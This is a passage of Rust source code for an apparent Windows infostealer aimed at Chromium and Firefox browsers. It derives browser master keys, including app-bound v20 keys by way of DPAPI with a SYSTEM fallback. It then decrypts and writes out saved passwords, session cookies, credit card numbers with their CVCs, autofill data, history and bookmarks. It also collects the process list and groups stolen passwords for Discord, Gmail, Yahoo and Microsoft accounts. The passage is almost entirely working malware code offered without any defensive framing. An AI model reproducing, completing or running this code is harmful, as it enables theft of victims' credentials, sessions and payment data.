        debug!("Found app_bound_encrypted_key ({} bytes)", abe_b64.len());
        if let Ok(raw) = BASE64.decode(abe_b64) {
            if raw.len() > 4 && &raw[..4] == b"APPB" {
                let encrypted_blob = &raw[4..];
                let system_blob = try_dpapi_with_system_fallback(encrypted_blob);
                if let Some(sb) = system_blob {
                    debug!("ABE system blob length after DPAPI fallback: {}", sb.len());
                    if let Ok(user_decrypted) = dpapi_unprotect(&sb) {
                        if let Ok(parsed) = parse_key_blob(&user_decrypted) {
                            if let Some(mk) = derive_v20_master_key(&parsed, key_name) {
                                if mk.len() >= 32 {
                                    v20_key = Some(mk);
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // Legacy encrypted key (v10)
    if let Some(enc_b64) = os_crypt.get("encrypted_key").and_then(|v| v.as_str()) {
        debug!("Found encrypted_key ({} bytes)", enc_b64.len());
        if let Ok(raw) = BASE64.decode(enc_b64) {
            if raw.len() > 5 && &raw[..5] == b"DPAPI" {
                if let Some(dec) = try_dpapi_with_system_fallback(&raw[5..]) {
                    if dec.len() >= 32 {
                        legacy_key = Some(dec[dec.len()-32..].to_vec());
                    }
                }
            } else if raw.len() >= 32 {
                legacy_key = Some(raw[raw.len()-32..].to_vec());
            }
        }
    }

    debug!("Master key result: v20_len={}, legacy_len={}",
        v20_key.as_ref().map(|k| k.len()).unwrap_or(0),
        legacy_key.as_ref().map(|k| k.len()).unwrap_or(0));
    (v20_key, legacy_key)
}

// ---------------------------------------------------------------------------
// General decrypt function for Chromium blobs
// ---------------------------------------------------------------------------

fn remove_pkcs7_padding(data: &[u8]) -> Vec<u8> {
    if data.is_empty() { return data.to_vec(); }
    let pad_len = *data.last().unwrap() as usize;
    if pad_len >= 1 && pad_len <= 16 && data[data.len()-pad_len..].iter().all(|&b| b == pad_len as u8) {
        data[..data.len()-pad_len].to_vec()
    } else {
        data.to_vec()
    }
}

fn try_decrypt_empty_blob(encrypted_value: &[u8]) -> Option<String> {
    let prefix = &encrypted_value[..3];
    if encrypted_value.len() == 31 && (prefix == b"v10" || prefix == b"v11" || prefix == b"v20") {
        return Some(String::new());
    }
    None
}

fn is_decrypt_failure(value: &str) -> bool {
    value == "DECRYPT_FAILED" || value.starts_with("DECRYPT_FAILED:")
}

fn decrypt_aes_gcm_value(
    encrypted_value: &[u8],
    master_key: Option<&[u8]>,
    fallback_key: Option<&[u8]>,
    domain_hash_prefix: bool,
    is_password: bool,
) -> String {
    if encrypted_value.len() < 3 { return String::new(); }
    if let Some(empty) = try_decrypt_empty_blob(encrypted_value) {
        return empty;
    }
    let prefix = &encrypted_value[..3];
    let mut keys: Vec<&[u8]> = vec![];
    if let Some(k) = master_key { keys.push(k); }
    if let Some(k) = fallback_key {
        if keys.iter().all(|&k2| k2 != k) { keys.push(k); }
    }
    if keys.is_empty() { return "NO_MASTER_KEY".to_string(); }

    let mut last_err = String::new();
    for key in &keys {
        if key.len() < 32 { continue; }
        let key = &key[..32];
        if prefix == b"v10" || prefix == b"v11" || prefix == b"v20" {
            if encrypted_value.len() < 3 + 12 + 16 { continue; }
            let iv = &encrypted_value[3..15];
            let tag = &encrypted_value[encrypted_value.len()-16..];
            let ct = &encrypted_value[15..encrypted_value.len()-16];
            let cipher = match Aes256Gcm::new_from_slice(key) {
                Ok(c) => c,
                Err(_) => continue,
            };
            let mut data = ct.to_vec();
            data.extend_from_slice(tag);
            match cipher.decrypt(Nonce::from_slice(iv), data.as_ref()) {
                Ok(plain) => {
                    let mut payload = plain.to_vec();
                    if is_password && payload.len() > 32 {
                        payload = payload[32..].to_vec();
                    } else if domain_hash_prefix && payload.len() > 32 {
                        payload = remove_pkcs7_padding(&payload[32..]);
                    } else if !payload.is_empty() {
                        payload = remove_pkcs7_padding(&payload);
                    }
                    return String::from_utf8_lossy(&payload).to_string();
                }
                Err(e) => { last_err = format!("{:?}", e); continue; }
            }
        } else {
            // Try DPAPI
            if let Ok(dec) = dpapi_unprotect(encrypted_value) {
                return String::from_utf8_lossy(&dec).to_string();
            }
        }
    }
    debug!("AES-GCM decrypt failed: {}", last_err);
    "DECRYPT_FAILED".to_string()
}

// ---------------------------------------------------------------------------
// SQLite copy helper
// ---------------------------------------------------------------------------

fn fetch_sqlite_copy(original: &Path) -> Option<PathBuf> {
    let temp = std::env::temp_dir();
    let rand_suffix: String = rand::thread_rng()
        .sample_iter(&rand::distributions::Alphanumeric)
        .take(8)
        .map(char::from)
        .collect();
    let stem = original.file_stem()?.to_str()?;
    let dest = temp.join(format!("{}_{}.db", stem, rand_suffix));
    if fs::copy(original, &dest).is_err() { return None; }
    // copy WAL/SHM if exist
    let original_name = original.file_name()?.to_str()?;
    for ext in &["-wal", "-shm"] {
        let sidecar_name = format!("{}{}", original_name, ext);
        let sidecar = original.with_file_name(&sidecar_name);
        if sidecar.exists() {
            let dest_name = format!("{}_{}{}", stem, rand_suffix, ext);
            let dest_sidecar = temp.join(&dest_name);
            let _ = fs::copy(&sidecar, &dest_sidecar);
        }
    }
    Some(dest)
}

fn get_db_version(conn: &Connection) -> i32 {
    conn.query_row("SELECT value FROM meta WHERE key='version'", [], |row| row.get(0))
        .unwrap_or(0)
}

fn sqlite_file_uri(path: &Path) -> String {
    let mut p = path.to_string_lossy().replace('\\', "/");
    if !p.starts_with("/") && p.chars().nth(1) == Some(':') {
        p.insert_str(0, "/");
    }
    format!("file://{}?mode=ro", p)
}

// ---------------------------------------------------------------------------
// Chromium data extraction
// ---------------------------------------------------------------------------

fn chrome_time_to_unix_seconds(chrome_time_usec: i64) -> i64 {
    if chrome_time_usec <= 0 { return 0; }
    let secs = chrome_time_usec / 1_000_000;
    let unix = secs - 11644473600;
    unix.max(0)
}

fn extract_bookmarks(profile_path: &Path) -> Vec<String> {
    let bookmarks_path = profile_path.join("Bookmarks");
    if !bookmarks_path.exists() { return vec![]; }
    let file = match fs::read_to_string(&bookmarks_path) {
        Ok(f) => f,
        Err(_) => return vec![],
    };
    let data: serde_json::Value = match serde_json::from_str(&file) {
        Ok(v) => v,
        Err(_) => return vec![],
    };
    let mut bookmarks = vec![];
    fn process_node(node: &serde_json::Value, bookmarks: &mut Vec<String>) {
        if let Some(map) = node.as_object() {
            if map.get("type").and_then(|v| v.as_str()) == Some("url") {
                let name = map.get("name").and_then(|v| v.as_str()).unwrap_or("Unknown");
                let url = map.get("url").and_then(|v| v.as_str()).unwrap_or("Unknown");
                bookmarks.push(format!("{}\t{}", name, url));
            }
            if let Some(children) = map.get("children").and_then(|v| v.as_array()) {
                for child in children {
                    process_node(child, bookmarks);
                }
            }
        }
    }
    if let Some(roots) = data.get("roots").and_then(|v| v.as_object()) {
        for root in roots.values() {
            process_node(root, &mut bookmarks);
        }
    }
    bookmarks
}

fn extract_history(profile_path: &Path) -> Vec<String> {
    let history_db = profile_path.join("History");
    if !history_db.exists() { return vec![]; }
    let Some(db_copy) = fetch_sqlite_copy(&history_db) else { return vec![]; };
    let mut history = vec![];
    {
        let Ok(conn) = Connection::open(&db_copy) else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(mut stmt) = conn.prepare("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 1000") else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(rows) = stmt.query_map([], |row| {
            let url: String = row.get(0).unwrap_or_default();
            let title: Option<String> = row.get(1).ok();
            let count: i32 = row.get(2).unwrap_or(0);
            let last: i64 = row.get(3).unwrap_or(0);
            Ok((url, title.unwrap_or_default(), count, last))
        }) else { return vec![]; };
        for row in rows.flatten() {
            let (url, title, count, last) = row;
            let date = chrono::DateTime::from_timestamp(chrome_time_to_unix_seconds(last), 0)
                .map(|d| d.format("%Y-%m-%d %H:%M:%S").to_string())
                .unwrap_or("Unknown".to_string());
            history.push(format!("{}\t{}\t{}\t{}", url, title, count, date));
        }
    }
    let _ = fs::remove_file(&db_copy);
    history
}

fn extract_credit_cards(profile_path: &Path, master_key: Option<&[u8]>, fallback_key: Option<&[u8]>) -> Vec<String> {
    let web_data = profile_path.join("Web Data");
    if !web_data.exists() { return vec![]; }
    let Some(db_copy) = fetch_sqlite_copy(&web_data) else { return vec![]; };
    let Ok(conn) = Connection::open(&db_copy) else { let _ = fs::remove_file(&db_copy); return vec![]; };
    let mut cards = vec![];
    let mut local_cvcs: HashMap<String, Vec<u8>> = HashMap::new();
    {
        let mut stmt = conn.prepare("SELECT guid, value_encrypted FROM local_stored_cvc").ok();
        if let Some(ref mut s) = stmt {
            let rows = s.query_map([], |row| {
                Ok((row.get::<_, String>(0).unwrap_or_default(), row.get::<_, Vec<u8>>(1).unwrap_or_default()))
            }).ok();
            if let Some(rows) = rows {
                for r in rows.flatten() {
                    local_cvcs.insert(r.0, r.1);
                }
            }
        }
    }
    let mut server_cvcs: HashMap<String, Vec<u8>> = HashMap::new();
    {
        let mut stmt = conn.prepare("SELECT instrument_id, value_encrypted FROM server_stored_cvc").ok();
        if let Some(ref mut s) = stmt {
            let rows = s.query_map([], |row| {
                Ok((row.get::<_, i64>(0).unwrap_or(0).to_string(), row.get::<_, Vec<u8>>(1).unwrap_or_default()))
            }).ok();
            if let Some(rows) = rows {
                for r in rows.flatten() {
                    server_cvcs.insert(r.0, r.1);
                }
            }
        }
    }
    {
        let mut stmt = conn.prepare("SELECT guid, name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards").ok();
        if let Some(ref mut s) = stmt {
            let rows = s.query_map([], |row| {
                let guid: String = row.get(0).unwrap_or_default();
                let name: String = row.get(1).unwrap_or_default();
                let exp_m: i32 = row.get(2).unwrap_or(0);
                let exp_y: i32 = row.get(3).unwrap_or(0);
                let enc_num: Vec<u8> = row.get(4).unwrap_or_default();
                Ok((guid, name, exp_m, exp_y, enc_num))
            }).ok();
            if let Some(rows) = rows {
                for r in rows.flatten() {
                    let (guid, name, exp_m, exp_y, enc_num) = r;
                    let num = decrypt_aes_gcm_value(&enc_num, master_key, fallback_key, false, true);
                    let cvc = local_cvcs.get(&guid)
                        .map(|enc| decrypt_aes_gcm_value(enc, master_key, fallback_key, false, true))
                        .filter(|v| !is_decrypt_failure(v) && v != "NO_MASTER_KEY")
                        .unwrap_or("N/A".to_string());
                    cards.push(format!(
                        "================\nGUID: {}\nNAME: {}\nNUMBER: {}\nVALID: {}/{}\nCVC: {}\nTYPE: Local Card",
                        guid, name, num, exp_m, exp_y, cvc
                    ));
                }
            }
        }
    }
    {
        let mut stmt = conn.prepare("SELECT id, name_on_card, exp_month, exp_year, last_four FROM masked_credit_cards").ok();
        if let Some(ref mut s) = stmt {
            let rows = s.query_map([], |row| {
                let id: i64 = row.get(0).unwrap_or(0);
                let name: String = row.get(1).unwrap_or_default();
                let exp_m: i32 = row.get(2).unwrap_or(0);
                let exp_y: i32 = row.get(3).unwrap_or(0);
                let last_four: String = row.get(4).unwrap_or_default();
                Ok((id, name, exp_m, exp_y, last_four))
            }).ok();
            if let Some(rows) = rows {
                for r in rows.flatten() {
                    let (id, name, exp_m, exp_y, last_four) = r;
                    let num = format!("**** **** **** {}", last_four);
                    let cvc = server_cvcs.get(&id.to_string())
                        .map(|enc| decrypt_aes_gcm_value(enc, master_key, fallback_key, false, true))
                        .filter(|v| !is_decrypt_failure(v) && v != "NO_MASTER_KEY")
                        .unwrap_or("N/A".to_string());
                    cards.push(format!(
                        "================\nID: {}\nNAME: {}\nNUMBER: {}\nVALID: {}/{}\nCVC: {}\nTYPE: Masked/Server Card",
                        id, name, num, exp_m, exp_y, cvc
                    ));
                }
            }
        }
    }
    drop(conn);
    let _ = fs::remove_file(&db_copy);
    cards
}

fn process_chromium_browser(browser_id: &str, cfg: &ChromiumConfig) {
    let user_profile = PathBuf::from(std::env::var("USERPROFILE").unwrap_or_default());
    let data_path = user_profile.join(cfg.data_path);
    if !data_path.exists() { return; }
    let local_state_path = user_profile.join(cfg.local_state);
    let (v20_key, legacy_key) = get_master_key(&local_state_path, cfg.key_name);
    if v20_key.is_none() && legacy_key.is_none() {
        warn!("No master key obtained for {}", cfg.name);
        if is_credential_guard_active() {
            error!("Credential Guard active - v20 decryption blocked.");
        }
    }
    let profiles: Vec<_> = fs::read_dir(&data_path).unwrap()
        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().map(|ft| ft.is_dir()).unwrap_or(false)
            && (e.file_name() == "Default" || e.file_name().to_string_lossy().starts_with("Profile")))
        .collect();
    info!("Found {} Chromium profiles for {}", profiles.len(), cfg.name);

    for profile_dir in profiles {
        let profile_name = profile_dir.file_name().to_str().unwrap().to_lowercase();
        let out_dir = OUTPUT_BASE_DIR.join(browser_id).join(&profile_name);
        fs::create_dir_all(&out_dir).unwrap();
        info!("Processing Chromium profile: {} -> {}", profile_name, out_dir.display());

        // Bookmarks
        let bookmarks = extract_bookmarks(&profile_dir.path());
        if !bookmarks.is_empty() {
            let mut f = File::create(out_dir.join("bookmarks.txt")).unwrap();
            writeln!(f, "# Name\tURL").unwrap();
            for b in &bookmarks { writeln!(f, "{}", b).unwrap(); }
        }

        // History
        let history = extract_history(&profile_dir.path());
        if !history.is_empty() {
            let mut f = File::create(out_dir.join("history.txt")).unwrap();
            writeln!(f, "# URL\tTitle\tVisit Count\tLast Visit").unwrap();
            for h in &history { writeln!(f, "{}", h).unwrap(); }
        }

        // Credit Cards
        let cards = extract_credit_cards(&profile_dir.path(), v20_key.as_deref(), legacy_key.as_deref());
        if !cards.is_empty() {
            let mut f = File::create(out_dir.join("credit_cards.txt")).unwrap();
            writeln!(f, "# Credit Cards").unwrap();
            for c in &cards { writeln!(f, "{}\n", c).unwrap(); }
        }

        // Cookies
        let cookie_db = profile_dir.path().join("Network").join("Cookies");
        if cookie_db.exists() {
            if let Some(copy) = fetch_sqlite_copy(&cookie_db) {
                if let Ok(conn) = Connection::open_with_flags(&copy, OpenFlags::SQLITE_OPEN_READ_ONLY) {
                    let db_version = get_db_version(&conn);
                    let has_domain_hash = db_version >= 24;
                    debug!("Cookie DB version: {}, has_domain_hash: {}", db_version, has_domain_hash);
                    let mut stmt = conn.prepare(
                        "SELECT host_key, name, path, expires_utc, is_secure, is_httponly, CAST(encrypted_value AS BLOB), value FROM cookies"
                    ).unwrap();
                    let rows = stmt.query_map([], |row| {
                        Ok((
                            row.get::<_, String>(0)?,
                            row.get::<_, String>(1)?,
                            row.get::<_, String>(2)?,
                            row.get::<_, i64>(3).unwrap_or(0),
                            row.get::<_, bool>(4).unwrap_or(false),
                            row.get::<_, bool>(5).unwrap_or(false),
                            row.get::<_, Vec<u8>>(6).ok(),
                            row.get::<_, String>(7).ok(),
                        ))
                    }).unwrap();
                    let mut out = String::from("# Netscape HTTP Cookie File\n");
                    out.push_str("# domain\tflag\tpath\tsecure\thttponly\texpiration\tname\tvalue\n");
                    let mut success = 0;
                    let mut total = 0;
                    for row in rows.flatten() {
                        let (host, name, path, expires, secure, httponly, enc, plain) = row;
                        let val = if let Some(ref enc) = enc {
                            if enc.len() > 3 {
                                total += 1;
                                let dec = decrypt_aes_gcm_value(enc, v20_key.as_deref(), legacy_key.as_deref(), has_domain_hash, false);
                                if !is_decrypt_failure(&dec) && dec != "NO_MASTER_KEY" { success += 1; }
                                dec
                            } else { String::new() }
                        } else { plain.unwrap_or_default() };
                        let flag = if host.starts_with('.') { "TRUE" } else { "FALSE" };
                        let secure_str = if secure { "TRUE" } else { "FALSE" };
                        let httponly_str = if httponly { "TRUE" } else { "FALSE" };
                        let unix_exp = chrome_time_to_unix_seconds(expires);
                        let path = if path.is_empty() { "/".to_string() } else { path };
                        out.push_str(&format!("{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\n",
                            host, flag, path, secure_str, httponly_str, unix_exp, name, val));
                    }
                    debug!("Decrypted {}/{} encrypted cookies", success, total);
                    fs::write(out_dir.join("cookies.txt"), out).ok();
                }
                let _ = fs::remove_file(&copy);
            }
        }

        // Passwords
        let logins_db = profile_dir.path().join("Login Data");
        if logins_db.exists() {
            if let Some(copy) = fetch_sqlite_copy(&logins_db) {
                if let Ok(conn) = Connection::open_with_flags(&copy, OpenFlags::SQLITE_OPEN_READ_ONLY) {
                    let mut stmt = conn.prepare("SELECT origin_url, username_value, password_value FROM logins").unwrap();
                    let rows = stmt.query_map([], |row| {
                        Ok((
                            row.get::<_, String>(0)?,
                            row.get::<_, String>(1)?,
                            row.get::<_, Vec<u8>>(2).ok(),
                        ))
                    }).unwrap();
                    let mut out = String::from("# Origin URL\tUsername\tPassword\n");
                    let mut success = 0;
                    let mut total = 0;
                    for row in rows.flatten() {
                        let (origin, username, enc_pass) = row;
                        let password = if let Some(enc) = enc_pass {
                            if enc.len() > 3 {
                                total += 1;
                                let dec = decrypt_aes_gcm_value(&enc, v20_key.as_deref(), legacy_key.as_deref(), false, true);
                                if !is_decrypt_failure(&dec) && dec != "NO_MASTER_KEY" { success += 1; }
                                dec
                            } else { String::new() }
                        } else { String::new() };
                        out.push_str(&format!("{}\t{}\t{}\n", origin, username, password));
                    }
                    debug!("Decrypted {}/{} encrypted passwords", success, total);
                    fs::write(out_dir.join("passwords.txt"), out).ok();
                }
                let _ = fs::remove_file(&copy);
            }
        }
    }
}

// ---------------------------------------------------------------------------
// Gecko (Firefox) data extraction
// ---------------------------------------------------------------------------

fn get_gecko_profile_dirs(browser_data_path: &Path) -> Vec<PathBuf> {
    let profiles_ini = browser_data_path.join("profiles.ini");
    let mut candidates = vec![];
    if profiles_ini.exists() {
        if let Ok(ini) = ini::Ini::load_from_file(&profiles_ini) {
            for (sec, prop) in ini.iter() {
                if sec.map(|s| s.starts_with("Profile")).unwrap_or(false) {
                    if let Some(path_val) = prop.get("Path") {
                        let mut candidate = PathBuf::from(path_val);
                        if candidate.is_relative() {
                            candidate = browser_data_path.join(candidate);
                        }
                        if candidate.exists() && candidate.is_dir() {
                            candidates.push(candidate);
                        }
                    }
                }
            }
        }
    }
    if !candidates.is_empty() {
        let mut seen = std::collections::HashSet::new();
        candidates.retain(|p| seen.insert(p.canonicalize().unwrap_or(p.clone())));
        return candidates;
    }
    // fallback: look for markers
    let markers = ["key4.db", "cookies.sqlite", "places.sqlite", "logins.json", "formhistory.sqlite"];
    fs::read_dir(browser_data_path).unwrap()
        .filter_map(|e| e.ok())
        .filter(|e| e.file_type().map(|ft| ft.is_dir()).unwrap_or(false))
        .filter(|e| markers.iter().any(|m| e.path().join(m).exists()))
        .map(|e| e.path())
        .collect()
}

fn extract_gecko_bookmarks(profile_path: &Path) -> Vec<String> {
    let places_db = profile_path.join("places.sqlite");
    if !places_db.exists() { return vec![]; }
    let Some(db_copy) = fetch_sqlite_copy(&places_db) else { return vec![]; };
    let bookmarks = {
        let Ok(conn) = Connection::open(&db_copy) else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(mut stmt) = conn.prepare("SELECT b.title, p.url FROM moz_bookmarks b JOIN moz_places p ON b.fk = p.id WHERE b.type = 1") else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(rows) = stmt.query_map([], |row| {
            let title: Option<String> = row.get(0).ok();
            let url: String = row.get(1).unwrap_or_default();
            Ok(format!("{}\t{}", title.unwrap_or("Unknown".to_string()), url))
        }) else { return vec![]; };
        rows.filter_map(|r| r.ok()).collect::<Vec<_>>()
    };
    let _ = fs::remove_file(&db_copy);
    bookmarks
}

fn extract_gecko_history(profile_path: &Path) -> Vec<String> {
    let places_db = profile_path.join("places.sqlite");
    if !places_db.exists() { return vec![]; }
    let Some(db_copy) = fetch_sqlite_copy(&places_db) else { return vec![]; };
    let history = {
        let Ok(conn) = Connection::open(&db_copy) else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(mut stmt) = conn.prepare("SELECT url, title, visit_count, last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 1000") else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(rows) = stmt.query_map([], |row| {
            let url: String = row.get(0).unwrap_or_default();
            let title: Option<String> = row.get(1).ok();
            let count: i32 = row.get(2).unwrap_or(0);
            let last: Option<i64> = row.get(3).ok();
            let date = last.map(|l| {
                let secs = (l / 1_000_000) - 11644473600;
                chrono::DateTime::from_timestamp(secs, 0)
                    .map(|d| d.format("%Y-%m-%d %H:%M:%S").to_string())
                    .unwrap_or("Unknown".to_string())
            }).unwrap_or("Unknown".to_string());
            Ok(format!("{}\t{}\t{}\t{}", url, title.unwrap_or_default(), count, date))
        }) else { return vec![]; };
        rows.filter_map(|r| r.ok()).collect::<Vec<_>>()
    };
    let _ = fs::remove_file(&db_copy);
    history
}

fn extract_gecko_autofill(profile_path: &Path) -> Vec<String> {
    let form_db = profile_path.join("formhistory.sqlite");
    if !form_db.exists() { return vec![]; }
    let Some(db_copy) = fetch_sqlite_copy(&form_db) else { return vec![]; };
    let entries = {
        let Ok(conn) = Connection::open(&db_copy) else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(mut stmt) = conn.prepare("SELECT fieldname, value, timesUsed, firstUsed, lastUsed FROM moz_formhistory") else { let _ = fs::remove_file(&db_copy); return vec![]; };
        let Ok(rows) = stmt.query_map([], |row| {
            let field: String = row.get(0).unwrap_or_default();
            let value: String = row.get(1).unwrap_or_default();
            let times: i32 = row.get(2).unwrap_or(0);
            Ok(format!("Field: {}\nValue: {}\nTimes Used: {}\n", field, value, times))
        }) else { return vec![]; };
        rows.filter_map(|r| r.ok()).collect::<Vec<_>>()
    };
    let _ = fs::remove_file(&db_copy);
    entries
}

fn process_gecko_browser(browser_id: &str, cfg: &GeckoConfig) {
    let user_profile = PathBuf::from(std::env::var("USERPROFILE").unwrap_or_default());
    let data_path = user_profile.join(cfg.data_path);
    if !data_path.exists() { return; }
    let nss = NSSHandler::new(browser_id);
    let profiles = get_gecko_profile_dirs(&data_path);
    info!("Found {} Gecko profiles for {}", profiles.len(), cfg.name);

    for profile_dir in profiles {
        let profile_name = profile_dir.file_name().unwrap().to_str().unwrap();
        let out_dir = OUTPUT_BASE_DIR.join(browser_id).join(profile_name);
        fs::create_dir_all(&out_dir).unwrap();
        info!("Processing Gecko profile: {}", profile_dir.display());

        let profile_key = FirefoxKey4Handler::get_master_key(&profile_dir);
        let use_key4 = profile_key.is_some();
        let nss_ok = if !use_key4 {
            nss.init_profile(&profile_dir)
        } else { false };

        if !use_key4 && !nss_ok {
            error!("Skipping {} - no key4.db and NSS init failed", profile_dir.display());
            continue;
        }

        // Cookies
        let cookies_db = profile_dir.join("cookies.sqlite");
        if cookies_db.exists() {
            if let Some(copy) = fetch_sqlite_copy(&cookies_db) {
                if let Ok(conn) = Connection::open(&copy) {
                    let mut stmt = conn.prepare(
                        "SELECT host, name, path, expiry, isSecure, isHttpOnly, value FROM moz_cookies"
                    ).unwrap();
                    let rows = stmt.query_map([], |row| {
                        Ok((
                            row.get::<_, String>(0)?,
                            row.get::<_, String>(1)?,
                            row.get::<_, String>(2)?,
                            row.get::<_, i64>(3).unwrap_or(0),
                            row.get::<_, bool>(4).unwrap_or(false),
                            row.get::<_, bool>(5).unwrap_or(false),
                            row.get::<_, String>(6)?,
                        ))
                    }).unwrap();
                    let mut out = String::from("# Netscape HTTP Cookie File\n");
                    for row in rows.flatten() {
                        let (host, name, path, expiry, secure, httponly, mut value) = row;
                        if value.starts_with('~') {
                            if use_key4 {
                                if let Some(key) = &profile_key {
                                    let b64 = &value[1..];
                                    if let Ok(enc) = BASE64.decode(b64) {
                                        if enc.len() >= 3 + 12 + 16 {
                                            let iv = &enc[3..15];
                                            let ct = &enc[15..enc.len()-16];
                                            let tag = &enc[enc.len()-16..];
                                            if let Ok(cipher) = Aes256Gcm::new_from_slice(key) {
                                                let mut data = ct.to_vec();
                                                data.extend_from_slice(tag);
                                                if let Ok(plain) = cipher.decrypt(Nonce::from_slice(iv), data.as_ref()) {
                                                    value = String::from_utf8_lossy(&plain).to_string();
                                                }
                                            }
                                        }
                                    }
                                }
                            } else if nss_ok {
                                if let Some(dec) = nss.decrypt(&value) {
                                    value = dec;
                                }
                            }
                        }
                        let flag = if host.starts_with('.') { "TRUE" } else { "FALSE" };
                        let secure_str = if secure { "TRUE" } else { "FALSE" };
                        let httponly_str = if httponly { "TRUE" } else { "FALSE" };
                        let path = if path.is_empty() { "/".to_string() } else { path };
                        out.push_str(&format!("{}\t{}\t{}\t{}\t{}\t{}\t{}\t{}\n",
                            host, flag, path, secure_str, httponly_str, expiry, name, value));
                    }
                    fs::write(out_dir.join("cookies.txt"), out).ok();
                }
                let _ = fs::remove_file(&copy);
            }
        }

        // Logins
        let logins_json = profile_dir.join("logins.json");
        if logins_json.exists() {
            if let Ok(file) = fs::read_to_string(&logins_json) {
                if let Ok(data) = serde_json::from_str::<serde_json::Value>(&file) {
                    let logins = data.get("logins").and_then(|v| v.as_array());
                    if let Some(logins) = logins {
                        let mut out = String::from("# Firefox Passwords\n");
                        for login in logins {
                            let host = login.get("hostname").and_then(|v| v.as_str()).unwrap_or("Unknown");
                            let enc_user = login.get("encryptedUsername").and_then(|v| v.as_str()).unwrap_or("");
                            let enc_pass = login.get("encryptedPassword").and_then(|v| v.as_str()).unwrap_or("");
                            let mut dec_user = enc_user.to_string();
                            let mut dec_pass = enc_pass.to_string();
                            if use_key4 && profile_key.is_some() {
                                let key = profile_key.as_ref().unwrap();
                                if let Ok(enc) = BASE64.decode(enc_user) {
                                    if enc.len() >= 3 + 12 + 16 {
                                        let iv = &enc[3..15];
                                        let ct = &enc[15..enc.len()-16];
                                        let tag = &enc[enc.len()-16..];
                                        if let Ok(cipher) = Aes256Gcm::new_from_slice(key) {
                                            let mut data = ct.to_vec();
                                            data.extend_from_slice(tag);
                                            if let Ok(plain) = cipher.decrypt(Nonce::from_slice(iv), data.as_ref()) {
                                                dec_user = String::from_utf8_lossy(&plain).to_string();
                                            }
                                        }
                                    }
                                }
                                if let Ok(enc) = BASE64.decode(enc_pass) {
                                    if enc.len() >= 3 + 12 + 16 {
                                        let iv = &enc[3..15];
                                        let ct = &enc[15..enc.len()-16];
                                        let tag = &enc[enc.len()-16..];
                                        if let Ok(cipher) = Aes256Gcm::new_from_slice(key) {
                                            let mut data = ct.to_vec();
                                            data.extend_from_slice(tag);
                                            if let Ok(plain) = cipher.decrypt(Nonce::from_slice(iv), data.as_ref()) {
                                                dec_pass = String::from_utf8_lossy(&plain).to_string();
                                            }
                                        }
                                    }
                                }
                            }
                            if nss_ok {
                                if let Some(d) = nss.decrypt(enc_user) { dec_user = d; }
                                if let Some(d) = nss.decrypt(enc_pass) { dec_pass = d; }
                            }
                            out.push_str(&format!("URL: {}\nUsername: {}\nPassword: {}\n\n", host, dec_user, dec_pass));
                        }
                        fs::write(out_dir.join("passwords.txt"), out).ok();
                    }
                }
            }
        }

        // Bookmarks
        let bookmarks = extract_gecko_bookmarks(&profile_dir);
        if !bookmarks.is_empty() {
            let mut f = File::create(out_dir.join("bookmarks.txt")).unwrap();
            writeln!(f, "# Name\tURL").unwrap();
            for b in &bookmarks { writeln!(f, "{}", b).unwrap(); }
        }

        // History
        let history = extract_gecko_history(&profile_dir);
        if !history.is_empty() {
            let mut f = File::create(out_dir.join("history.txt")).unwrap();
            writeln!(f, "# URL\tTitle\tVisit Count\tLast Visit").unwrap();
            for h in &history { writeln!(f, "{}", h).unwrap(); }
        }

        // Autofill
        let autofills = extract_gecko_autofill(&profile_dir);
        if !autofills.is_empty() {
            let mut f = File::create(out_dir.join("auto_fills.txt")).unwrap();
            for a in &autofills { writeln!(f, "{}", a).unwrap(); }
        }
    }
    if nss.loaded { nss.shutdown(); }
}

// ---------------------------------------------------------------------------
// Save process list (for debugging)
// ---------------------------------------------------------------------------

fn save_process_list(output_dir: &Path) {
    let proc_file = output_dir.join("process.txt");
    let output = std::process::Command::new("powershell")
        .args(&["-NoProfile", "-Command",
            "Get-CimInstance Win32_Process | Select-Object ProcessId,Name,ExecutablePath,CommandLine,ParentProcessId,WorkingSetSize | ConvertTo-Json -Depth 1"])
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).to_string())
        .unwrap_or_default();
    if let Ok(procs) = serde_json::from_str::<serde_json::Value>(&output) {
        let procs = if let Some(arr) = procs.as_array() { arr.clone() } else { vec![procs] };
        if let Ok(mut f) = File::create(&proc_file) {
            for proc in &procs {
                writeln!(f, "PID: {}", proc.get("ProcessId").and_then(|v| v.as_i64()).unwrap_or(0)).unwrap();
                writeln!(f, "Name: {}", proc.get("Name").and_then(|v| v.as_str()).unwrap_or("")).unwrap();
                writeln!(f, "ExecutablePath: {}", proc.get("ExecutablePath").and_then(|v| v.as_str()).unwrap_or("")).unwrap();
                writeln!(f, "CommandLine: {}", proc.get("CommandLine").and_then(|v| v.as_str()).unwrap_or("")).unwrap();
                writeln!(f, "ParentProcessId: {}", proc.get("ParentProcessId").and_then(|v| v.as_i64()).unwrap_or(0)).unwrap();
                writeln!(f, "WorkingSetSize: {}", proc.get("WorkingSetSize").and_then(|v| v.as_i64()).unwrap_or(0)).unwrap();
                writeln!(f).unwrap();
            }
        }
    }
}

// ---------------------------------------------------------------------------
// Summaries
// ---------------------------------------------------------------------------

fn summarize_passwords(output_root: &Path) {
    let target_domains = vec!["discord", "gmail", "yahoo", "live", "microsoft"];
    let mut grouped: HashMap<&str, Vec<String>> = HashMap::new();
    for domain in &target_domains { grouped.insert(domain, vec![]); }

    for entry in walkdir::WalkDir::new(output_root) {
        if let Ok(entry) = entry {
            if entry.file_name() == "passwords.txt" {
                if let Ok(content) = fs::read_to_string(entry.path()) {
                    for entry_block in content.split("\n\n") {
                        if entry_block.trim().is_empty() { continue; }
                        let mut url = String::new();
                        let mut password = String::new();
                        for line in entry_block.lines() {
                            if let Some(rest) = line.strip_prefix("URL: ") { url = rest.trim().to_lowercase(); }
